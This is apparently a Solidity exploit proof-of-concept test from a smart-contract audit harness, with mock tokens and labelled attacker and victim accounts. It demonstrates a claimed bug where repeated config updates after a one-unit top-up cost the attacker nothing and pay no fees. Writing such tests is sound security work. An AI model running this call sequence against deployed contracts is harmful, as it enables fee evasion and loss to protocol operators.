// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L03_r2 is ExhibitHarness {
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(victim, 1000e18);
        mockToken.mint(attacker, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // victim creates an agent normally, paying the create cost
        vm.prank(victim);
        bytes32 reqId = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "https://server", address(mockToken)
        );

        // attacker (as a worker) picks up the deployment so status != Issued
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, reqId);

        // attacker seeds a tiny top-up credit
        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), 1);

        uint256 feeBefore = mockToken.balanceOf(feeWallet);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // attacker repeatedly updates config, claiming costs come from inflated credit
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 5; i++) {
            blueprint.updateWorkerDeploymentConfig(
                address(mockToken), projectId, reqId, "cfg"
            );
        }
        vm.stopPrank();

        uint256 feeGained = mockToken.balanceOf(feeWallet) - feeBefore;
        uint256 attackerPaid = attackerBefore - mockToken.balanceOf(attacker);

        // Claimed vulnerability: updates cost nothing (drained from credit, no real tokens moved)
        assertTrue(attackerPaid == 0, "attacker paid real tokens");
        assertTrue(feeGained == 0, "fee wallet received tokens");
    }
}

